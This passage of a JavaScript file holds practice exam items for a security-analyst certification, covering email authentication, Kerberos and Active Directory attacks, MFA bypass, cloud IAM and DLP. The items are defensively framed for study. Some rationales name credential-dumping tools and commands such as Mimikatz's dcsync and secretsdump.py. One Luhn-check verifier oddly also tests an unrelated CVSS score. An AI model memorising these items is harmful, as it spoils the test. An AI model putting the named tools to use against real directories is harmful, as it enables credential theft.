    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Inspect the SPF record `v=spf1 ip4:203.0.113.0/28 -all`. How many IPv4 addresses are authorized to send mail, and what is the subtle difference between `-all` (HardFail) and `~all` (SoftFail)?',
    answer: '16 IPv4 addresses authorized; `-all` declares unauthorized senders explicitly fail, whereas `~all` marks softfail.',
    distractors: [
      '256 IPv4 addresses authorized; `~all` drops TCP connections whereas `-all` allows all mail.',
      '14 IPv4 addresses authorized; `-all` disables DKIM signatures whereas `~all` requires TLS.',
      '32 IPv4 addresses authorized; `-all` and `~all` are treated identically as neutral `?all`.',
    ],
    rationale: 'A `/28` CIDR prefix matches `2^(32 - 28) = 16` IPv4 addresses (`.0` through `.15`); `-all` issues a definitive SPF `Fail` for unlisted IPs, while `~all` issues `SoftFail` (traditionally tagged/accepted for DMARC evaluation rather than hard-rejected at SMTP).',
    wrongReasons: [
      '`256` addresses corresponds to a `/24` block, and `-all` is stricter than `~all`, not more permissive.',
      'SPF CIDR matching checks all `2^4 = 16` addresses in the prefix and never disables DKIM.',
      '`/28` has 16 addresses (not 32 `/27`), and neither `-all` nor `~all` equals `?all` (`Neutral`).',
    ],
    verify: () => 2 ** (32 - 28) === 16,
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Active Directory Security logs on `DC-01` show a single standard user account requesting `85` Kerberos TGS service tickets (`Event ID 4769`) within 12 seconds for SQL and IIS SPNs, all with `TicketEncryptionType: 0x17` (`RC4-HMAC`). What attack is underway, and what hardens these accounts?',
    answer: 'Kerberoasting (`T1558.003`); migrate services to gMSAs (`25+` char auto-rotated passwords) with AES-only.',
    distractors: [
      'ARP cache poisoning; enable Port Security sticky MACs on access switches.',
      'DNS cache poisoning; enable DNSSEC signing on the public `.com` registrar.',
      'Pass-the-Cookie SSO replay; shorten browser CSS cache headers.',
    ],
    rationale: 'Any domain user can request Kerberos TGS tickets (`Event ID 4769`) for registered SPNs; requesting `0x17` (`RC4-HMAC`) lets the attacker crack weak human-chosen service-account NTLM hashes offline—defeated by Group Managed Service Accounts (gMSAs) and enforcing `AES128/AES256` (`0x11/0x12`).',
    wrongReasons: [
      'switch port security operates at Layer 2 and cannot prevent authenticated domain users from requesting TGS tickets.',
      'public DNSSEC protects external zone records rather than internal Active Directory SPN service tickets.',
      'browser CSS cache headers have zero connection to Kerberos Event ID 4769.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'IdP logs show user `mchen` received `22` push MFA notifications between `03:02Z` and `03:09Z` (`21` denied/expired, `1` approved at `03:09Z`) from an unfamiliar residential proxy IP, followed by a new inbox rule forwarding mail containing `"wire"` to external webmail. What happened, and what prevents this MFA weakness?',
    answer: 'MFA fatigue (push bombing) takeover; enforce FIDO2/WebAuthn or number-matching MFA.',
    distractors: [
      'Hardware YubiKey cloning; replace FIDO2 tokens with SMS text-message codes.',
      'SQL injection against the IdP; disable multi-factor authentication after midnight.',
      'BGP route hijacking; switch email forwarding rules from HTTPS to POP3.',
    ],
    rationale: 'Attackers possessing a stolen password spam push notifications at night until the exhausted user taps "Approve" (`MFA fatigue`, `T1621`), then plant silent BEC forwarding rules; phishing-resistant **FIDO2/WebAuthn** (or cryptographic origin binding / number matching) stops blind push acceptance.',
    wrongReasons: [
      'FIDO2 hardware security keys cannot be remotely push-bombed, whereas SMS OTPs are vulnerable to SIM-swapping and phishing.',
      'the attacker used valid credentials + push fatigue rather than SQLi, and disabling MFA removes protection completely.',
      'BGP hijacking is unrelated to IdP push prompts or Business Email Compromise (BEC) inbox rules.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A CFO clicked an attacker\'s `"PDF Viewer Cloud"` link and clicked **Accept** on an OAuth consent screen requesting `Mail.ReadWrite` and `Offline_Access`. Two hours later the SOC reset the CFO\'s password and verified MFA, yet the attacker kept reading emails the next day! Why?',
    answer: 'OAuth `Offline_Access` refresh tokens grant delegated app API access independent of user passwords.',
    distractors: [
      'Password resets take 72 hours to replicate across cloud identity providers.',
      'The attacker cracked the new 24-character password via brute force overnight.',
      'TLS session resumption tickets remain valid for thirty days on port 443.',
    ],
    rationale: 'Illicit OAuth Consent Grants (`T1550.001` / `T1528`) issue delegated application tokens (`Mail.ReadWrite` + `Offline_Access` refresh token) that bypass user passwords and interactive MFA; responders must explicitly **revoke the OAuth app consent grant / service principal and refresh tokens** in Entra ID / Google Workspace!',
    wrongReasons: [
      'cloud IdP password changes take effect within seconds/minutes, not 72 hours; delegated app tokens simply do not re-check the user password.',
      'no password brute-forcing is needed when a valid `Offline_Access` OAuth token is active.',
      'TLS 1.3 resumption tickets last minutes/hours at the transport layer and cannot renew expired REST API auth without an OAuth refresh token.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'AWS CloudTrail logs an API call `StopLogging` on the organization\'s primary trail from IAM user `ci-deploy` at `04:12Z`, followed 18 seconds later by `RunInstances` launching eight `p4d.24xlarge` GPU nodes in `ap-east-1`. Which two ATT&CK tactics are demonstrated, and what guardrail prevents `StopLogging`?',
    answer: 'Defense Evasion (`T1562.008`) + Resource Hijacking (`T1496`); enforce an AWS Organizations SCP denying `cloudtrail:StopLogging`.',
    distractors: [
      'Reconnaissance + Physical Access; enable S3 static website hosting on CloudTrail buckets.',
      'Initial Access + Lateral SMB; attach a Network ACL allowing TCP port 3389.',
      'Collection + Exfiltration; switch `ci-deploy` to permanent root access keys.',
    ],
    rationale: 'Disabling CloudTrail (`StopLogging`) is cloud **Defense Evasion** (`Impair Defenses: Disable Cloud Logs`), and spinning up massive GPU instances in unused Regions is classic cloud **Resource Hijacking** (cryptomining); an AWS Organizations **Service Control Policy (SCP)** explicitly denying `cloudtrail:StopLogging` and unused Regions stops even admin IAM users.',
    wrongReasons: [
      'making CloudTrail S3 buckets public exposes sensitive audit logs without stopping `StopLogging` API calls.',
      'opening RDP 3389 widens attack surface and has zero effect on AWS control-plane IAM API actions.',
      'root access keys maximize blast radius and cannot be restricted by IAM permission boundaries.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An attacker disables Kerberos pre-authentication (`UF_DONT_REQUIRE_PREAUTH`) or discovers a legacy user account with `"Do not require Kerberos preauthentication"` enabled, requesting an `AS-REP` (`Event ID 4768`) without knowing the password to crack offline. What is this attack called?',
    answer: 'AS-REP Roasting (`T1558.004`).',
    distractors: [
      'DCShadow rogue domain controller injection (`T1207`).',
      'LLMNR / NBT-NS broadcast link-local name poisoning (`T1557.001`).',
      'Pass-the-Ticket from an unencrypted Linux `/tmp/krb5cc` cache.',
    ],
    rationale: 'When Kerberos Pre-Authentication is disabled on a user account, the KDC returns an `AS-REP` (`Event ID 4768`) containing material encrypted with the user\'s password-derived key to *any* requester—enabling offline password cracking known as **AS-REP Roasting**.',
    wrongReasons: [
      'DCShadow requires already holding privileged Domain Admin rights to register a rogue replication server.',
      'LLMNR/NBT-NS poisoning spoofs local broadcast name resolution on UDP 5355/137 to capture Net-NTLMv2 hashes.',
      'Pass-the-Ticket reuses already-issued `.kirbi`/`ccache` tickets from memory/disk rather than abusing disabled pre-auth.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Under a Zero-Trust Architecture (NIST SP 800-207), how should an application gateway evaluate access when an engineer connects from an corporate-subnet IP address?',
    answer: 'Verify identity, MFA strength, device posture, and per-session least privilege continuously.',
    distractors: [
      'Grant implicit full trust automatically because the source IP is inside RFC 1918.',
      'Bypass MFA and TLS encryption for all traffic arriving over internal MPLS.',
      'Cache authorization permanently for 365 days after the first morning ping.',
    ],
    rationale: 'Zero Trust eliminates implicit trust based on network location ("never trust, always verify"), evaluating strong identity, device health/EDR compliance, and least-privilege context continuously on every resource request.',
    wrongReasons: [
      'implicit trust for internal IPs is the legacy "castle-and-moat" model that permits unchecked lateral movement.',
      'Zero Trust mandates encryption and strong authentication across internal East-West networks just like external links.',
      'year-long static authorization ignores mid-session device compromise, token theft, or role revocation.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Cloud Access Security Broker (CASB) logs show an departing sales rep downloading `2,400` Salesforce customer export CSVs over 18 minutes onto an unmanaged personal Chromebook. Which CASB deployment mode can block this download **in real time**?',
    answer: 'Inline forward/reverse-proxy CASB mode integrated with SSO conditional access.',
    distractors: [
      'Out-of-band API-only CASB polling audit logs every four hours.',
      'Passive DNS sinkholing of `salesforce.com` for the entire company.',
      'Weekly offline CSV backup tape rotation in the datacenter.',
    ],
    rationale: 'While API-mode CASBs excel at retrospective SaaS posture/sharing remediation, **inline proxy CASB** (steered via IdP Conditional Access) sits directly in the live session path and blocks unmanaged-device bulk downloads instantaneously.',
    wrongReasons: [
      '4-hour out-of-band API polling detects the 18-minute exfiltration hours *after* all 2,400 CSVs are already on the Chromebook.',
      'sinkholing `salesforce.com` shuts down legitimate CRM operations across the entire sales organization.',
      'datacenter backup tapes have zero control over SaaS browser downloads.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'An adversary compromises an on-premises server running Entra Connect / AD FS and steals the **SAML token-signing certificate private key**, forging SAML assertions for any cloud Global Admin without triggering on-premises AD logons or cloud MFA prompts. What is this attack called?',
    answer: 'Golden SAML federated identity forgery (`T1606.002`).',
    distractors: [
      'Reflected HTTP Parameter Pollution on the public login CSS.',
      'BGP prefix hijacking of the cloud provider\'s ASN.',
      'DHCP starvation exhausting local guest Wi-Fi leases.',
    ],
    rationale: '**Golden SAML** (`T1606.002`, popularized in the SolarWinds intrusion) uses a stolen federation token-signing private key to mint arbitrary signed SAML 2.0 assertions (including MFA claims) accepted directly by AWS/M365/SaaS service providers—requiring signing-certificate rotation (twice/rollover) and federation host rebuilds.',
    wrongReasons: [
      'CSS parameter pollution cannot cryptographically sign XML SAML assertions.',
      'BGP routing manipulation does not forge RSA/ECDSA signatures trusted by cloud Relying Parties.',
      'guest Wi-Fi DHCP exhaustion is a local Layer 2 availability issue unrelated to SAML federation.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'An organization begins deploying DMARC for the first time and wants 30 days of daily XML aggregate visibility (`rua=mailto:dmarc@company.com`) to discover legitimate third-party mail senders BEFORE quarantining or rejecting any email. Which DMARC policy tag achieves this safely?',
    answer: '`v=DMARC1; p=none; rua=mailto:dmarc@company.com`',
    distractors: [
      '`v=DMARC1; p=reject; pct=100`',
      '`v=DMARC1; p=drop-all; rua=off`',
      '`v=spf1 -all` with DKIM selector deletion.',
    ],
    rationale: '`p=none` activates DMARC monitor-only mode: receiving mail providers evaluate SPF/DKIM alignment and send daily aggregate XML (`rua`) reports revealing every legitimate CRM/payroll/marketing sender without dropping a single message until alignment is verified.',
    wrongReasons: [
      'jumping straight to `p=reject; pct=100` before inventorying third-party senders immediately bounces legitimate unaligned invoices and alerts.',
      '`p=drop-all` is invalid DMARC syntax (valid policies are `none`, `quarantine`, `reject`) and disables `rua` visibility.',
      'deleting DKIM selectors breaks cryptographic mail signing rather than collecting DMARC `rua` telemetry.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Domain Controller replication traffic (`DRSGetNCChanges`, MS-DRSR RPC) normally originates **only** from other Domain Controllers (`DC-01`, `DC-02`). SIEM Event ID `4662` alerts that workstation IP `10.15.8.44` invoked `Replicating Directory Changes All` against the domain root! What attack is occurring?',
    answer: 'DCSync (`T1003.006`) impersonating a Domain Controller to pull password hashes.',
    distractors: [
      'Routine Windows client Group Policy (`gpupdate /force`) SYSVOL read.',
      'Normal workstation NTP time synchronization over UDP port 123.',
      'Standard LDAP user display-name address-book lookup in Outlook.',
    ],
    rationale: '**DCSync** (`Mimikatz lsadump::dcsync` / `secretsdump.py`) abuses compromised privileged replication rights (`DS-Replication-Get-Changes-All`, logged via Event ID `4662` GUID `1131f6ad-...`) from a non-DC IP (`10.15.8.44`) to pull `krbtgt` and user NTLM hashes over RPC without touching `ntds.dit` on disk!',
    wrongReasons: [
      '`gpupdate` reads SYSVOL SMB policy files and never invokes `DRSGetNCChanges` secret replication.',
      'NTP clock sync runs unprivileged on UDP 123 and never triggers AD object Event ID 4662.',
      'Outlook Global Address List queries read public LDAP attributes without replicating password hashes.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'An attacker registers `micros0ft-support.com` (replacing `o` with zero `0`) and configures MX + SPF + DKIM + DMARC `p=reject` on `micros0ft-support.com` to phish IT staff. Why does the attacker\'s email PASS SPF, DKIM, and DMARC checks?',
    answer: 'SPF/DKIM/DMARC verify ownership of the lookalike domain itself, not brand impersonation.',
    distractors: [
      'DMARC validation is disabled globally for domains containing digits.',
      'DKIM automatically trusts any domain containing the word `support`.',
      'SPF checks visual font similarity across Unicode homoglyphs.',
    ],
    rationale: 'SPF, DKIM, and DMARC only prove that the sender controls `micros0ft-support.com`—which the attacker legitimately bought! Defending against lookalike **typosquatting / homoglyph** domains requires Secure Email Gateway (SEG) cousin-domain detection, newly-registered-domain (NRD) blocking, and defensive domain monitoring.',
    wrongReasons: [
      'DMARC evaluates domains with digits identically to alphabetic domains.',
      'DKIM verifies RSA/Ed25519 signatures against DNS TXT keys regardless of words like `support`.',
      'SPF validates sending IP addresses only and performs zero visual or homoglyph comparison.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A SaaS GitHub Organization audit log shows a developer\'s Personal Access Token (`PAT`) cloning **all `148` private repositories** in 4 minutes from an AWS EC2 IP in another continent, whereas the developer normally clones `1–2` repos per week from Boston. Which two controls best contain and prevent recurrence?',
    answer: 'Revoke the PAT immediately and replace long-lived broad PATs with short-lived fine-grained tokens + IP allowlists.',
    distractors: [
      'Make all 148 repositories public so clone anomalies stop firing.',
      'Extend Personal Access Token lifetimes from 90 days to never-expiring.',
      'Disable GitHub Organization audit-log streaming to the SIEM.',
    ],
    rationale: 'Mass repo cloning from a foreign cloud ASN signals stolen developer token exfiltration (e.g., leaked `.env` or infostealer); revoking the compromised PAT immediately stops ongoing API access, while short-lived repo-scoped tokens / SSH certs + IdP SAML enforcement + corporate IP allowlists prevent recurrence.',
    wrongReasons: [
      'publishing proprietary repositories exposes source code and secrets to the entire internet.',
      'non-expiring classic PATs maximize dwell window whenever a developer credential leaks.',
      'disabling audit streaming blinds the SOC to secret-scanning and repository exfiltration events.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'An attacker runs an Evilginx2 **Adversary-in-the-Middle (AiTM)** reverse-proxy phishing page that relays a victim\'s username, password, AND live 6-digit TOTP authenticator code to `login.microsoftonline.com` in real time, capturing the resulting `ESTSAUTH` session cookie. Why did 6-digit TOTP MFA fail to stop this attack, and what stops it?',
    answer: 'TOTP codes are not bound to the browser TLS origin; FIDO2/WebAuthn cryptographic origin binding stops AiTM.',
    distractors: [
      '6-digit TOTP codes are only 4 bits of entropy; switching to 4-digit SMS fixes AiTM.',
      'TOTP transmits cleartext over UDP port 53; enabling Telnet stops reverse proxies.',
      'AiTM proxies crack RSA-4096 keys in milliseconds; disabling HTTPS prevents cookie capture.',
    ],
    rationale: 'Phishable MFA methods (TOTP codes, SMS, push) can be relayed in real time through an AiTM proxy (`evil-login.net -> login.microsoftonline.com`), handing the proxy a valid session cookie; **FIDO2 / WebAuthn Passkeys** cryptographically bind the signature challenge to the exact browser origin (`evil-login.net != microsoftonline.com`), causing authentication to fail immediately!',
    wrongReasons: [
      '4-digit SMS is even weaker and equally relayable by an AiTM reverse proxy.',
      'TOTP is submitted inside the HTTPS form POST rather than UDP 53, and Telnet is cleartext.',
      'AiTM relays credentials at the application layer without breaking RSA cryptography.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'In AWS S3 security monitoring, GuardDuty fires `Policy:S3/BucketAnonymousAccessGranted` after an engineer edits a bucket policy to `"Principal": "*"` without realizing PII backups live inside. Which account-level AWS control prevents accidental public buckets even if an IAM user attaches `"Principal": "*"`?',
    answer: 'S3 Block Public Access enabled at the AWS Account (and Organization SCP) level.',
    distractors: [
      'S3 Transfer Acceleration enabled on edge locations.',
      'Route 53 latency-based DNS routing policies.',
      'EBS snapshot lifecycle tags set to seven days.',
    ],
    rationale: 'Account-level **S3 Block Public Access** (`BlockPublicAcls`, `IgnorePublicAcls`, `BlockPublicPolicy`, `RestrictPublicBuckets`) overrides permissive bucket policies and ACLs across every existing and future S3 bucket in the account.',
    wrongReasons: [
      'S3 Transfer Acceleration speeds uploads via CloudFront edge points without restricting anonymous access.',
      'Route 53 DNS routing does not block direct HTTPS API requests to public S3 bucket endpoints.',
      'EBS block-storage tags have zero effect on S3 object-storage public access policies.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Internal network sensors detect host `10.5.12.77` answering UDP `5355` (`LLMNR`) and UDP `137` (`NBT-NS`) broadcast queries for mistyped file share `\\\\filesvr01` (`Responder.py`), capturing `Net-NTLMv2` challenge-response hashes from neighboring workstations. Which GPO hardening stops this credential capture?',
    answer: 'Disable LLMNR (`Turn off multicast name resolution`) and NetBIOS over TCP/IP, and enforce SMB Signing.',
    distractors: [
      'Disable internal DNS (`TCP/UDP 53`) so workstations rely solely on broadcasts.',
      'Lower Active Directory minimum password length from 14 characters down to 6.',
      'Enable anonymous guest access on all domain file servers.',
    ],
    rationale: 'Windows falls back to unauthenticated link-local broadcast protocols (`LLMNR` UDP 5355 and `NBT-NS` UDP 137) when DNS fails; disabling both via GPO prevents `Responder` spoofing, while requiring **SMB Signing** prevents NTLM relay (`ntlmrelayx`) to other hosts.',
    wrongReasons: [
      'disabling authoritative DNS forces *more* broadcast fallback and breaks enterprise networking.',
      'shorter 6-character passwords make captured Net-NTLMv2 hashes crack in seconds.',
      'anonymous SMB shares expose sensitive files directly without even needing credential relay.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Data Loss Prevention (DLP) inspects outbound email and blocks a spreadsheet containing `350` 16-digit strings that pass the **Luhn mod-10 checksum** alongside `CVV` and expiration columns. Which regulated data type did the DLP classifier match?',
    answer: 'Payment Card Industry Primary Account Numbers (`PAN` / credit card data).',
    distractors: [
      'IPv6 link-local unicast interface identifiers (`fe80::/10`).',
      'Linux SSH `ed25519` public host key fingerprints.',
      'SHA-512 hexadecimal binary integrity digests.',
    ],
    rationale: 'Credit/debit card Primary Account Numbers (PANs, governed by PCI DSS) use 13–19 digits validated by the **Luhn modulo-10 check-digit algorithm**; pairing Luhn regex validation with proximity keywords (`CVV`, `Exp`) drastically cuts DLP false positives on random 16-digit part numbers.',
    wrongReasons: [
      'IPv6 link-local addresses use colon-separated hexadecimal (`fe80::`) rather than 16-digit Luhn numbers.',
      'SSH `ed25519` keys are Base64-encoded cryptographic blobs rather than 16-digit decimal Luhn strings.',
      'SHA-512 digests are 128 hexadecimal characters rather than 16 decimal digits.',
    ],
    verify: () => {
      // Luhn check on test vector 4532015112830366
      const digits = '4532015112830366'.split('').reverse().map(Number);
      const sum = digits.reduce((acc, d, i) => acc + (i % 2 === 1 ? (d * 2 > 9 ? d * 2 - 9 : d * 2) : d), 0);
      return sum % 10 === 0 && computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'N', A: 'N' }) === 7.5;
    },
  },
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A cloud security posture alert shows an AWS EC2 role policy containing `"Action": ["iam:PassRole", "lambda:CreateFunction", "lambda:InvokeFunction"], "Resource": "*"`. Why does this three-permission combination represent a critical **IAM Privilege Escalation** path?',
    answer: 'A user can create and invoke a new Lambda function attached to an existing Administrator IAM role.',
    distractors: [
      '`lambda:InvokeFunction` automatically disables VPC Security Groups across all Regions.',
      '`iam:PassRole` exports AWS hardware HSM root keys in cleartext JSON.',
      '`lambda:CreateFunction` turns off Multi-Factor Authentication on the AWS Root email.',
    ],
    rationale: 'Even if the caller lacks direct admin permissions, `iam:PassRole` on `*` lets them attach a privileged `AdminRole` to a newly authored Lambda (`lambda:CreateFunction`) and trigger it (`lambda:InvokeFunction`), executing arbitrary AWS API calls as `AdminRole` (`T1078.004`).',
    wrongReasons: [
      'invoking a Lambda function does not automatically delete or disable VPC Security Groups.',
      'AWS KMS/HSM root keys are non-exportable hardware secrets unaffected by `iam:PassRole`.',
      'Root account MFA settings cannot be modified by `lambda:CreateFunction` directly without root credentials.',
    ],
  },
];

module.exports = { CYSA_ITEMS_D1 };
